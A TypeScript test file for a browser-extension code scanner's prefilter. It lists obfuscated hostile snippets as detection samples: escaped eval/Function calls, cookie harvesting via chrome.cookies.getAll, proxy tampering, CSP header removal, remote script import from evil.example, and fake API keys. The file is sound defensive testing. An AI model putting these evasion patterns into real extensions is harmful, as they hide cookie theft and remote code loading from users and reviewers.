import { strToU8 } from 'fflate';
import { describe, expect, it } from 'vitest';
import { analyseCode } from './code';
import { Grams } from './grams';
import { ALWAYS_PARSE, findPlaces } from './prefilter';

const pad = `/*${' '.repeat(ALWAYS_PARSE)}*/`;
const grams = new Grams();
const places = (script: string) => {
  grams.load(script);
  return findPlaces(script, grams);
};
const key = (s: string) => `const k = "${s}";`;

/** One script per rule in code.ts, some written to hide the word a plain search would look for. */
const FLAGGED = [
  'eval(x)', 'eval /* ( */ (x)', 'eval // a\n (x)', '(window.eval)(x)', 'window[ "eval" /* a */ ](x)', 'eval?.(x)', 'Function("a", "b" + c)', 'Function(`${s}`)', '"use strict"; Function("return this")(); new Function(s)()',
  '\\u0065val(x)', 'window["ev\\x61l"](x)', 'new Function("a", s)', 'window["Function"](s)', '(Function)(s)', 'Function /* a */ (s)', '\\u{46}unction(s)',
  'e.management.setEnabled(t, !1)', 'e.management["set\\\nEnabled"](t)', 'chrome.proxy.settings.set({})', 'chrome["pro\\170y"]["settings"].set({})', 'chrome.cookies.getAll({})', 'chrome.cookies.getAll()', 'chrome?.cookies?.getAll({ session: true })', 'chrome.cookies /* a */ . getAll({ storeId })', 'c.cookies.getAll({ domain: d }); c.cookies.getAll({})', 'chrome.proxy.settings\n  .set({})', '(chrome.management).setEnabled(i, !1)',
 
  'c.webRequest.onHeadersReceived.addListener(f, {}, ["blocking"])', 'c.webRequest.onBeforeSendHeaders.addListener(f, {}, ["blocking"])', 'chrome.tabs.executeScript(1, { code: p })',
  'import("https://evil.example/x.js")', 'import(("https:\\/\\/evil.example/x.js"))', 'import(/* a */ "//evil.example/x.js")', 'const s = document.createElement("script"); s.src = "https://cdn.example/x.js";',
  'r({ header: "Content-Security-Policy", operation: "remove" })', 'r({ header: "\\x78-frame-options", operation: "r\\emove" })',
  Array.from({ length: 20 }, (_, i) => `var _0x${(0xa000 + i).toString(16)};`).join(''),
  key('AKIAABCDEFGHIJKLMNOP'), key(`-----BEGIN PRIVATE KEY-----\\n${'MIIEvQIBADANBgkq'.repeat(4)}`), key(`ghp_${'a1'.repeat(18)}`), key('xoxb-1234567890-abcdef'), key(`sk_live_${'a'.repeat(24)}`), key(`sk-ant-${'a'.repeat(40)}`),
];

describe('prefilter', () => {
  it.each(FLAGGED)('still parses %s', (script) => {
    const r = analyseCode(new Map([['a.js', strToU8(pad + script)]]), []);
    expect(r.code.findings().length + r.hardFails.length).toBeGreaterThan(0);
  });

  it.each(FLAGGED)('finds the same deep in functions and among others: %s', (script) => {
    const quiet = 'function q(a) { return a ? "}" : /[}]/.test(`${a}}`); }\n';
    const wrapped = `${quiet}(() => { ${quiet} const o = { m(a) { ${quiet} return function () { ${script}\n } } }; ${quiet} })();`;
    const read = (source: string) => {
      const { code, hardFails, seen, unreadable } = analyseCode(new Map([['a.js', strToU8(source)]]), []);
      return { rules: code.findings().map((f) => [f.rule, f.where?.length]), fails: hardFails.map((f) => f.rule), excerpts: Object.keys(seen.all()), unreadable };
    };
    const found = read(pad + wrapped);
    expect(found.rules.length + found.fails.length).toBeGreaterThan(0);
    // Small scripts are read in full.
    expect(found).toEqual(read(wrapped));
  });

  it('points at the place in the source, whatever escapes come before it', () => {
    const source = '"\\x41\\u{42}\\103\\n\\"\\\\\\u4e00\\/"; f(); window["\\x65val"](x); g()';
    const at = source.indexOf('\\x65');
    expect(places(source)).toEqual([at, source.indexOf('(x') + 1]);
  });

  it.each([
    'if (x instanceof Function) import("./chunk.js"); const re = /\\w+\\.settings/;',
    'const root = Function("return this")(); Function("r", "regeneratorRuntime = r")(t);',
    // The metadata every extension using webextension-polyfill carries.
    'const api = { management: { setEnabled: { minArgs: 2 } }, cookies: { getAll: { minArgs: 1 } }, tabs: { executeScript: { minArgs: 1 } } };',
    'chrome.cookies.getAll({ domain: d }, f); new FormData(f).getAll("a"); e.exports = "script-src \'unsafe-eval\'"',
    'chrome.scripting.executeScript({ target, files }); importScripts(r.p + r.u(e)); import(n);',
  ])('skips %s', (script) => {
    expect(places(pad + script)).toEqual([]);
  });

  it('stays quick on text written to slow it down', () => {
    const parts = ['eval/*', 'eval ', 'eval)', 'eval("', "Function('a',", 'cookies.', 'cookies["', 'cookies ', 'proxy.settings', 'tabs?.', 'import(', 'import ', 'src=', 'src ', '_0xabc', '_0x', '"remove', ' ', '(', ')', '\\', '\\u{', 'sk-', 'xoxb-', '-----BEGIN PRIVATE KEY-----'];
    const started = performance.now();
    for (const part of parts) for (const lead of ['', 'eval', 'import(', 'cookies', 'eval("a"', '_0xabc']) places(lead + part.repeat(300_000 / part.length));
    expect(performance.now() - started).toBeLessThan(3000);
  });
});
